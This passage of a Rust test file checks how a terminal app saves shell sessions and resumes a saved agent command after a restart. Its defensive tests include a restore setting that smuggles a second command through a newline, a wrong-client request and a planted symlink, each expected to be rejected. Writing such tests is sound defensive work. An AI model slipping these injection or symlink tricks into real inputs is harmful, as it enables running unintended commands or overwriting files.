use crate::restore::{RestoreTiming, ResumeFailure, ResumeState};
use crate::server::{RestartReport, Server};
use crate::session::Shell;
use crate::tests::{receive, send, TestDirectory};
use std::fs;
use std::io;
use std::os::unix::net::UnixStream;
use std::path::{Path, PathBuf};
use std::sync::{
    atomic::{AtomicBool, Ordering},
    Arc, Mutex,
};
use std::thread::{self, JoinHandle};
use std::time::{Duration, Instant};

const LAUNCH: u8 = 5;
const VIEW_ATTACH: u8 = 6;
const STOP: u8 = 9;
const SET_RESTORE: u8 = 21;
const READY: u8 = 0x81;
const OUTPUT: u8 = 0x82;
const END: u8 = 0x83;

/// One session owner on its own thread. Dropping it ends the owner without telling any client
/// that its sessions ended, which is what losing the machine looks like to the saved state.
pub(crate) struct Owner {
    pub(crate) path: PathBuf,
    stop: Arc<AtomicBool>,
    forget_allowed: Arc<AtomicBool>,
    /// Set when the server was asked to restart and has stopped its shells, as the owner loop does
    /// before it exits.
    restarted: Arc<Mutex<Option<RestartReport>>>,
    worker: Option<JoinHandle<io::Result<()>>>,
}

impl Owner {
    fn start(directory: &Path, name: &str, store: &Path, restore: bool) -> io::Result<Self> {
        Self::start_with(directory, name, store, restore, fast_timing(), online())
    }

    fn start_with(
        directory: &Path,
        name: &str,
        store: &Path,
        restore: bool,
        timing: RestoreTiming,
        network: Arc<AtomicBool>,
    ) -> io::Result<Self> {
        Self::start_full(directory, directory, name, store, None, restore, timing, network)
    }

    #[allow(clippy::too_many_arguments)]
    fn start_full(
        directory: &Path,
        run_directory: &Path,
        name: &str,
        store: &Path,
        legacy: Option<&Path>,
        restore: bool,
        timing: RestoreTiming,
        network: Arc<AtomicBool>,
    ) -> io::Result<Self> {
        let path = directory.join(name);
        let mut server = Server::bind(&path, |_| Ok(()), Shell::for_test())?
            .with_restore_store(store.to_path_buf())
            .with_run_directory(run_directory.to_path_buf())
            .with_restore_timing(timing)
            .with_network_check(move || network.load(Ordering::Acquire));
        if let Some(legacy) = legacy {
            server = server.with_legacy_restore_file(legacy.to_path_buf());
        }
        Self::run(path, server, restore)
    }

    /// Runs `server` on its own thread. Dropping the owner stops and joins it, even when an
    /// assertion has panicked in between.
    pub(crate) fn run(path: PathBuf, mut server: Server, restore: bool) -> io::Result<Self> {
        if restore {
            server.restore_saved_sessions();
            server.persist_restore_state(true);
        }
        let stop = Arc::new(AtomicBool::new(false));
        let forget_allowed = Arc::new(AtomicBool::new(true));
        let restarted = Arc::new(Mutex::new(None));
        let (stopping, forgetting, outcome) = (
            Arc::clone(&stop),
            Arc::clone(&forget_allowed),
            Arc::clone(&restarted),
        );
        let worker = thread::spawn(move || {
            while !stopping.load(Ordering::Acquire) {
                server.step_with_control(100, [None; 3])?;
                server.persist_restore_state(forgetting.load(Ordering::Acquire));
                if server.restart_due() {
                    server.prepare_restart()?;
                    let report = server.stop_for_restart();
                    *outcome.lock().map_err(|_| io::Error::other("poisoned"))? = Some(report);
                    return Ok(());
                }
            }
            Ok(())
        });
        Ok(Self {
            path,
            stop,
            forget_allowed,
            restarted,
            worker: Some(worker),
        })
    }

    pub(crate) fn connect(&self) -> io::Result<UnixStream> {
        let client = UnixStream::connect(&self.path)?;
        client.set_read_timeout(Some(Duration::from_secs(30)))?;
        Ok(client)
    }

    fn wait_for_restart(&self) -> RestartReport {
        wait_for("the owner to restart", || {
            self.restarted.lock().is_ok_and(|report| report.is_some())
        });
        self.restarted
            .lock()
            .expect("the restart report is readable")
            .take()
            .expect("the restart report was present")
    }

    fn restart_has_not_happened(&self) -> bool {
        self.restarted.lock().is_ok_and(|report| report.is_none())
    }

    fn shut_down(&mut self) -> io::Result<()> {
        self.stop.store(true, Ordering::Release);
        match self.worker.take() {
            Some(worker) => worker
                .join()
                .map_err(|_| io::Error::other("The terminal owner thread panicked"))?,
            None => Ok(()),
        }
    }
}

impl Drop for Owner {
    fn drop(&mut self) {
        if let Err(error) = self.shut_down() {
            eprintln!("Terminal owner failed: {error}");
        }
    }
}

pub(crate) fn fast_timing() -> RestoreTiming {
    RestoreTiming {
        // Generous, so a loaded machine cannot turn slowness into a failure. Tests that need a
        // window to pass set a short one and make their command outlast it.
        prompt_wait: Duration::from_secs(30),
        network_expiry: Duration::from_secs(60),
        launch_wait: Duration::from_secs(15),
        launcher_poll: Duration::ZERO,
        early_failure_window: Duration::from_secs(20),
        restore_retry: Duration::from_millis(100),
        age_refresh: Duration::from_secs(3600),
        backoff: vec![Duration::from_millis(60); 3],
        network_wait_cap: Duration::from_millis(400),
        network_poll: Duration::from_millis(20),
    }
}

fn online() -> Arc<AtomicBool> {
    Arc::new(AtomicBool::new(true))
}

const SESSION: [u8; 16] = [71; 16];
const CLIENT: [u8; 16] = [72; 16];

/// Startup file for a plain `sh`, read by every interactive instance, the launcher's included. It
/// announces the first prompt the way MyTerm's integration does. Nothing executable is written, so
/// no test can hit a "text file busy" race with another thread's fork.
fn env_file(owner: &Owner, name: &str, body: &str) -> io::Result<PathBuf> {
    let path = owner
        .path
        .parent()
        .ok_or_else(|| io::Error::other("no directory"))?
        .join(name);
    if !path.exists() {
        let temporary = path.with_extension("tmp");
        fs::write(&temporary, body)?;
        fs::rename(&temporary, &path)?;
    }
    Ok(path)
}

fn integrated_env(owner: &Owner) -> io::Result<String> {
    let path = env_file(
        owner,
        "integrated.env",
        "[ -z \"$MYTERM_TEST_CD\" ] || cd \"$MYTERM_TEST_CD\"\n\
         if [ -n \"$MYTERM_TEST_FLAG\" ]; then\n\
           if [ -e \"$MYTERM_TEST_FLAG\" ]; then echo x >> \"$MYTERM_TEST_FLAG.seen\"; cd \"$MYTERM_TEST_AFTER_FLAG_CD\"; else echo x >> \"$MYTERM_TEST_FLAG.started\"; fi\n\
         fi\n\
         printf '\\033]7338;%s\\007' \"$MYTERM_STARTUP_TOKEN\"\n",
    )?;
    Ok(format!(r#","ENV":"{}""#, path.display()))
}

/// A shell that announces its prompt and then ignores everything typed at it.
fn deaf_env(owner: &Owner) -> io::Result<String> {
    let path = env_file(
        owner,
        "deaf.env",
        "printf '\\033]7338;%s\\007' \"$MYTERM_STARTUP_TOKEN\"\nexec cat > /dev/null\n",
    )?;
    Ok(format!(r#","ENV":"{}""#, path.display()))
}

fn launch(owner: &Owner, directory: &Path) -> io::Result<UnixStream> {
    let environment = integrated_env(owner)?;
    launch_with(owner, directory, "/bin/sh", &environment)
}

fn launch_with(
    owner: &Owner,
    directory: &Path,
    shell: &str,
    extra_environment: &str,
) -> io::Result<UnixStream> {
    let mut socket = owner.connect()?;
    let mut payload = [SESSION, CLIENT].concat();
    payload.extend(
        format!(
            r#"{{"shell":"{shell}","arguments":["-i"],"cwd":"{}","environment":{{"MYTERM_TEST":"kept","MYTERM_STARTUP_TOKEN":"00000000-0000-0000-0000-000000000000"{extra_environment}}}}}"#,
            directory.display()
        )
        .as_bytes(),
    );
    send(&mut socket, LAUNCH, &payload)?;
    expect_ready(&mut socket)?;
    Ok(socket)
}

fn expect_ready(socket: &mut UnixStream) -> io::Result<()> {
    let (kind, payload) = receive(socket)?;
    assert_eq!(kind, READY, "{}", String::from_utf8_lossy(&payload));
    Ok(())
}

fn attach(owner: &Owner) -> io::Result<UnixStream> {
    let mut socket = owner.connect()?;
    send(&mut socket, VIEW_ATTACH, &[SESSION, CLIENT].concat())?;
    Ok(socket)
}

fn set_restore(owner: &Owner, settings: &str) -> io::Result<Vec<u8>> {
    let mut socket = owner.connect()?;
    send(
        &mut socket,
        SET_RESTORE,
        &[&SESSION[..], &CLIENT[..], settings.as_bytes()].concat(),
    )?;
    let (kind, payload) = receive(&mut socket)?;
    assert_eq!(kind, END);
    Ok(payload)
}

pub(crate) fn wait_for(description: &str, condition: impl Fn() -> bool) {
    let deadline = Instant::now() + Duration::from_secs(60);
    while !condition() {
        assert!(Instant::now() < deadline, "Timed out waiting for {description}");
        thread::sleep(Duration::from_millis(20));
    }
}

pub(crate) fn stored(store: &Path) -> String {
    fs::read_to_string(store).unwrap_or_default()
}

fn read_until(socket: &mut UnixStream, expected: &str) -> io::Result<String> {
    let mut output = Vec::new();
    while !String::from_utf8_lossy(&output).contains(expected) {
        let (kind, bytes) = receive(socket).map_err(|error| {
            io::Error::other(format!("{error}; saw {:?}", String::from_utf8_lossy(&output)))
        })?;
        if kind == OUTPUT {
            output.extend(bytes);
        } else if kind == END {
            return Err(io::Error::other(String::from_utf8_lossy(&bytes).into_owned()));
        }
        assert!(output.len() < 65_536, "Never saw {expected}");
    }
    Ok(String::from_utf8_lossy(&output).into_owned())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_lost_shell_comes_back_in_its_folder_and_runs_its_command_once() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let work = directory.0.join("agent-folder");
    fs::create_dir(&work)?;
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, &work)?;
        assert_eq!(
            set_restore(
                &owner,
                r#"{"command":"printf 'resumed-%s-%s\\n' \"$((20+22))\" \"${PWD##*/}\""}"#
            )?,
            b"Terminal restore saved"
        );
        wait_for("the restore command to reach disk", || {
            stored(&store).contains("resumed-")
        });
        let saved = stored(&store);
        assert!(saved.contains("MYTERM_TEST"));
        assert!(
            !saved.contains("MYTERM_STARTUP_TOKEN"),
            "a restored shell must not reuse the first client's startup token"
        );
    }

    let owner = Owner::start(&directory.0, "second", &store, true)?;
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    let output = read_until(&mut terminal, "resumed-42-agent-folder")?;
    assert!(!output.contains("No live terminal session"));

    // Reattaching must find the same shell, not run the command again.
    drop(terminal);
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    send(&mut terminal, 3, b"echo reattached-marker\n")?;
    let later = read_until(&mut terminal, "reattached-marker\r\n")?;
    assert_eq!(later.matches("resumed-42").count(), 0, "{later}");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn owner_restart_passes_the_antigravity_route_and_exact_id_to_the_launcher() -> io::Result<()> {
    use std::os::unix::fs::PermissionsExt;

    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let work = directory.0.join("agent-worktree");
    let bin = directory.0.join("bin");
    fs::create_dir(&work)?;
    fs::create_dir(&bin)?;
    let launcher = bin.join("agy");
    fs::write(
        &launcher,
        "#!/bin/sh\nprintf 'verified:%s:%s:%s:%s:%s\\n' \"${MYTERM_AGY_ROUTE:-none}\" \"${PWD##*/}\" \"$1\" \"$2\" \"$3\"\n",
    )?;
    fs::set_permissions(launcher, fs::Permissions::from_mode(0o755))?;
    let resources = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../Resources");
    let path = format!("{}:{}:/usr/bin:/bin", resources.display(), bin.display());

    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let integrated = integrated_env(&owner)?;
        let environment = format!(r#"{integrated},"PATH":"{path}","MYTERM_PANE_ID":"pane""#);
        let _terminal = launch_with(&owner, &directory.0, "/bin/sh", &environment)?;
        let settings = serde_json::json!({
            "command": "agy --remote-agent --conversation 'original-id'",
            "directory": work,
        });
        assert_eq!(
            set_restore(&owner, &settings.to_string())?,
            b"Terminal restore saved"
        );
        wait_for("the exact Antigravity command to reach disk", || {
            stored(&store).contains("original-id")
        });
    }

    let owner = Owner::start(&directory.0, "restored", &store, true)?;
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    read_until(
        &mut terminal,
        "verified:remote-agent:agent-worktree:--remote-agent:--conversation:original-id",
    )?;
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_session_that_ended_on_purpose_is_not_brought_back() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let mut terminal = launch(&owner, &directory.0)?;
        wait_for("the session to be saved", || stored(&store).contains("sessions"));
        assert!(stored(&store).contains(&"47".repeat(16)));
        send(&mut terminal, STOP, &[])?;
        wait_for("the stopped session to be forgotten", || {
            !stored(&store).contains(&"47".repeat(16))
        });
    }
    let owner = Owner::start(&directory.0, "second", &store, true)?;
    let mut terminal = attach(&owner)?;
    let (kind, payload) = receive(&mut terminal)?;
    assert_eq!(kind, END);
    assert_eq!(payload, b"No live terminal session matches this identifier");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn sessions_dying_during_shutdown_are_kept_for_the_next_start() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    wait_for("the session to be saved", || {
        stored(&store).contains(&"47".repeat(16))
    });
    owner.forget_allowed.store(false, Ordering::Release);
    // The shell ends while the owner is going down, which is not a decision to forget it.
    send(&mut terminal, 3, b"exit\n")?;
    assert!(String::from_utf8_lossy(&receive_end(&mut terminal)?).contains("Terminal shell ended"));
    thread::sleep(Duration::from_millis(500));
    assert!(stored(&store).contains(&"47".repeat(16)));
    Ok(())
}

fn receive_end(socket: &mut UnixStream) -> io::Result<Vec<u8>> {
    loop {
        let (kind, payload) = receive(socket)?;
        if kind == END {
            return Ok(payload);
        }
    }
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_missing_folder_leaves_the_pane_to_its_client() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let work = directory.0.join("gone-soon");
    fs::create_dir(&work)?;
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, &work)?;
        set_restore(&owner, r#"{"command":"echo should-not-run"}"#)?;
        wait_for("the restore command to reach disk", || {
            stored(&store).contains("should-not-run")
        });
    }
    fs::remove_dir(&work)?;
    let owner = Owner::start(&directory.0, "second", &store, true)?;
    let mut terminal = attach(&owner)?;
    let (kind, payload) = receive(&mut terminal)?;
    assert_eq!(kind, END);
    assert_eq!(payload, b"No live terminal session matches this identifier");
    wait_for("the stale spec to be dropped", || {
        !stored(&store).contains("should-not-run")
    });
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn restore_settings_reject_input_that_could_run_a_second_command() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &directory.0)?;
    for settings in [
        r#"{"command":"echo one\necho two"}"#,
        r#"{"command":""}"#,
        r#"{"directory":"relative/path"}"#,
        r#"{"unexpected":true}"#,
        "not json",
    ] {
        assert_eq!(
            set_restore(&owner, settings)?,
            b"Invalid terminal restore settings",
            "{settings}"
        );
    }
    // Wrong client: only the controlling client can change what comes back.
    let mut intruder = owner.connect()?;
    send(
        &mut intruder,
        SET_RESTORE,
        &[&SESSION[..], &[99u8; 16][..], b"{}"].concat(),
    )?;
    assert_eq!(
        receive(&mut intruder)?,
        (END, b"Terminal control changed. Refresh and try again.".to_vec())
    );
    // Clearing is `{}`.
    assert_eq!(set_restore(&owner, "{}")?, b"Terminal restore saved");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn unreadable_state_is_set_aside_and_does_not_block_start() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    fs::write(&store, b"{ broken")?;
    let owner = Owner::start(&directory.0, "first", &store, true)?;
    assert!(directory.0.join("restore.rejected").exists());
    let _terminal = launch(&owner, &directory.0)?;
    wait_for("a fresh state file", || stored(&store).contains("sessions"));
    Ok(())
}

/// Saves `command` for a shell in `work`, loses the owner, and starts another that restores it.
fn restart_with_command(
    directory: &TestDirectory,
    work: &Path,
    command: &str,
    network: Arc<AtomicBool>,
) -> io::Result<(Owner, UnixStream)> {
    restart_with_timing(directory, work, command, network, fast_timing())
}

fn restart_with_timing(
    directory: &TestDirectory,
    work: &Path,
    command: &str,
    network: Arc<AtomicBool>,
    timing: RestoreTiming,
) -> io::Result<(Owner, UnixStream)> {
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, work)?;
        let settings = format!(r#"{{"command":"{command}"}}"#);
        let reply = set_restore(&owner, &settings)?;
        assert_eq!(String::from_utf8_lossy(&reply), "Terminal restore saved");
        wait_for("the command to reach disk", || {
            stored(&store).contains("command")
        });
    }
    let owner = Owner::start_with(&directory.0, "second", &store, true, timing, network)?;
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    Ok((owner, terminal))
}

fn runs(work: &Path, file: &str) -> usize {
    fs::read_to_string(work.join(file)).map_or(0, |text| text.lines().count())
}

fn work_directory(directory: &TestDirectory) -> io::Result<PathBuf> {
    let work = directory.0.join("work");
    fs::create_dir(&work)?;
    Ok(work)
}

/// The list of earlier shells is damaged, so an agent may go on that nobody knows of.
#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_command_is_not_run_when_it_is_not_known_what_ran_before() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    let list = directory.0.join("restore.shells");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, &work)?;
        set_restore(&owner, r#"{"command":"echo ran >> runs"}"#)?;
        wait_for("the command to reach disk", || stored(&store).contains("command"));
    }
    assert!(list.exists());
    fs::write(&list, "{")?;
    // The second of these finds a list that the first one wrote again.
    for name in ["second", "third"] {
        let owner = Owner::start_with(&directory.0, name, &store, true, fast_timing(), online())?;
        let mut terminal = attach(&owner)?;
        expect_ready(&mut terminal)?;
        wait_for_resume(&owner, "failed", "stillRunning");
        assert_eq!(runs(&work, "runs"), 0, "{name}");
        assert!(stored(&list).contains("unread"), "{name}");
    }
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn an_early_failure_is_retried_until_the_command_succeeds() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let (_owner, mut terminal) = restart_with_command(
        &directory,
        &work,
        "n=$(cat count 2>/dev/null || echo 0); echo $((n+1)) > count; [ $n -ge 2 ]",
        online(),
    )?;
    wait_for("the third attempt", || {
        fs::read_to_string(work.join("count")).is_ok_and(|text| text.trim() == "3")
    });
    thread::sleep(Duration::from_millis(800));
    assert_eq!(fs::read_to_string(work.join("count"))?.trim(), "3");
    send(&mut terminal, 3, b"echo still-here\n")?;
    let output = read_until(&mut terminal, "still-here\r\n")?;
    assert!(!output.contains("could not be resumed"), "{output}");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_command_that_always_fails_stops_after_three_retries_and_says_so() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let (_owner, mut terminal) =
        restart_with_command(&directory, &work, "echo x >> runs; false", online())?;
    read_until(
        &mut terminal,
        "MyTerm: the agent could not be resumed automatically. The shell is ready.",
    )?;
    assert_eq!(runs(&work, "runs"), 4, "one attempt and three retries");
    thread::sleep(Duration::from_secs(1));
    assert_eq!(runs(&work, "runs"), 4, "it must not loop");
    send(&mut terminal, 3, b"echo prompt-works\n")?;
    read_until(&mut terminal, "prompt-works\r\n")?;
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_command_that_exits_cleanly_is_never_run_again() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let (_owner, _terminal) =
        restart_with_command(&directory, &work, "echo x >> runs", online())?;
    wait_for("the command", || runs(&work, "runs") == 1);
    thread::sleep(Duration::from_secs(1));
    assert_eq!(runs(&work, "runs"), 1);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_command_that_ran_past_the_window_is_not_retried() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let mut timing = fast_timing();
    timing.early_failure_window = Duration::from_millis(500);
    let (_owner, _terminal) = restart_with_timing(
        &directory,
        &work,
        "echo x >> runs; sleep 1.5; false",
        online(),
        timing,
    )?;
    wait_for("the command", || runs(&work, "runs") == 1);
    thread::sleep(Duration::from_secs(2));
    assert_eq!(runs(&work, "runs"), 1, "the person may have left it on purpose");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn the_resume_waits_for_the_network_and_runs_once_when_it_arrives() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let network = Arc::new(AtomicBool::new(false));
    let (_owner, mut terminal) = restart_with_command(
        &directory,
        &work,
        "echo x >> runs",
        Arc::clone(&network),
    )?;
    // The shell is up and usable while the command is held back.
    let notice = read_until(
        &mut terminal,
        "MyTerm: waiting for the network. The agent will resume when it is back.",
    )?;
    assert!(!notice.contains("printf"), "a notice is output, never typed input: {notice}");
    assert_eq!(runs(&work, "runs"), 0);

    network.store(true, Ordering::Release);
    wait_for("the held command", || runs(&work, "runs") == 1);
    thread::sleep(Duration::from_millis(800));
    assert_eq!(runs(&work, "runs"), 1);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn an_available_network_does_not_delay_the_resume() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let (_owner, mut terminal) =
        restart_with_command(&directory, &work, "echo x >> runs", online())?;
    wait_for("the command", || runs(&work, "runs") == 1);
    send(&mut terminal, 3, b"echo after\n")?;
    let output = read_until(&mut terminal, "after\r\n")?;
    assert!(!output.contains("waiting for the network"), "{output}");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_requested_run_goes_through_the_same_rules_and_happens_once() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &work)?;
    let settings = r#"{"command":"echo x >> runs","run":true}"#;
    assert_eq!(set_restore(&owner, settings)?, b"Terminal restore saved");
    wait_for("the command", || runs(&work, "runs") == 1);
    // The file shows the run as finished only once the owner has read its status.
    wait_for("the run to be recorded as finished", || {
        stored(&store).contains("completed_command")
    });
    // The command finished cleanly, so offering it again is refused instead of run again.
    assert_eq!(set_restore(&owner, settings)?, b"Terminal restore completed");
    thread::sleep(Duration::from_secs(1));
    assert_eq!(runs(&work, "runs"), 1);
    Ok(())
}

#[test]
fn the_system_reachability_check_answers_without_failing() {
    // The answer depends on the machine running the test, so only the call is checked.
    println!("network available: {}", crate::restore::network_available());
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn the_resume_is_not_typed_when_the_shell_never_reports_a_prompt() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch_with(&owner, &work, "/bin/sh", "")?;
        set_restore(&owner, r#"{"command":"echo x >> runs"}"#)?;
        wait_for("the command to reach disk", || stored(&store).contains("runs"));
    }
    let mut timing = fast_timing();
    timing.prompt_wait = Duration::from_millis(500);
    let owner = Owner::start_with(&directory.0, "second", &store, true, timing, online())?;
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    let output = read_until(&mut terminal, "so the saved command was not run")?;
    assert!(output.contains("echo x >> runs"), "the notice names the command: {output}");
    assert_eq!(runs(&work, "runs"), 0);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn the_resume_is_not_typed_when_a_startup_file_moved_the_shell() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let environment = integrated_env(&owner)?;
        let _terminal = launch_with(
            &owner,
            &work,
            "/bin/sh",
            &format!(r#"{environment},"MYTERM_TEST_CD":"/""#),
        )?;
        set_restore(&owner, r#"{"command":"echo x >> runs"}"#)?;
        wait_for("the command to reach disk", || stored(&store).contains("runs"));
    }
    let owner = Owner::start_with(&directory.0, "second", &store, true, fast_timing(), online())?;
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    // The shell is ready at once, so the notice can be drawn before anything attaches. The same
    // shell without the move runs its command (see the other restore tests), so the folder is
    // what held this one back.
    thread::sleep(Duration::from_millis(1500));
    assert_eq!(runs(&work, "runs"), 0);
    assert_eq!(runs(Path::new("/"), "runs"), 0);
    drop(terminal);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn typing_at_the_pane_cancels_a_held_resume() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let network = Arc::new(AtomicBool::new(false));
    let (_owner, mut terminal) =
        restart_with_command(&directory, &work, "echo x >> runs", Arc::clone(&network))?;
    // A terminal's own reply to a query is not typing.
    send(&mut terminal, 3, b"\x1b[?1;2c")?;
    send(&mut terminal, 3, b"echo mine\n")?;
    read_until(&mut terminal, "mine\r\n")?;
    network.store(true, Ordering::Release);
    thread::sleep(Duration::from_millis(1200));
    assert_eq!(runs(&work, "runs"), 0, "the person got there first");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn clearing_the_command_cancels_a_held_resume() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let network = Arc::new(AtomicBool::new(false));
    let (owner, _terminal) =
        restart_with_command(&directory, &work, "echo x >> runs", Arc::clone(&network))?;
    assert_eq!(
        set_restore(&owner, r#"{"revision":10}"#)?,
        b"Terminal restore saved"
    );
    network.store(true, Ordering::Release);
    thread::sleep(Duration::from_millis(1200));
    assert_eq!(runs(&work, "runs"), 0);
    assert!(!stored(&directory.0.join("restore.json")).contains("runs"));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn an_older_restore_request_cannot_undo_a_newer_one() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &directory.0)?;
    set_restore(&owner, r#"{"command":"echo newer","revision":5}"#)?;
    set_restore(&owner, r#"{"revision":3}"#)?;
    assert!(stored(&store).contains("echo newer"));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_stop_is_on_disk_before_it_is_acknowledged() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    wait_for("the session to be saved", || stored(&store).contains(&"47".repeat(16)));
    // Even while shutting down, an explicit stop is a decision, not a hangup.
    owner.forget_allowed.store(false, Ordering::Release);
    send(&mut terminal, STOP, &[])?;
    assert_eq!(receive_end(&mut terminal)?, b"Terminal session stopped");
    assert!(!stored(&store).contains(&"47".repeat(16)));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_clean_finish_leaves_nothing_to_resume_after_the_next_restart() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let (_owner, _terminal) =
        restart_with_command(&directory, &work, "echo x >> runs", online())?;
    wait_for("the command", || runs(&work, "runs") == 1);
    wait_for("the saved command to be cleared", || {
        !stored(&directory.0.join("restore.json")).contains("\"command\"")
    });
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn the_network_wait_expires() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, &work)?;
        set_restore(&owner, r#"{"command":"echo x >> runs"}"#)?;
        wait_for("the command to reach disk", || stored(&store).contains("runs"));
    }
    let network = Arc::new(AtomicBool::new(false));
    let mut timing = fast_timing();
    timing.network_wait_cap = Duration::from_millis(200);
    timing.network_expiry = Duration::from_millis(700);
    let owner = Owner::start_with(&directory.0, "second", &store, true, timing, Arc::clone(&network))?;
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    read_until(&mut terminal, "the network did not return")?;
    network.store(true, Ordering::Release);
    thread::sleep(Duration::from_millis(800));
    assert_eq!(runs(&work, "runs"), 0, "an expired resume must not fire later");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn saved_state_keeps_only_harmless_environment_and_is_written_privately() -> io::Result<()> {
    use std::os::unix::fs::{symlink, PermissionsExt};
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    // A planted link where the temporary file goes must not redirect the write.
    let victim = directory.0.join("victim");
    fs::write(&victim, "untouched")?;
    symlink(&victim, directory.0.join("restore.tmp"))?;
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch_with(
        &owner,
        &directory.0,
        "/bin/sh",
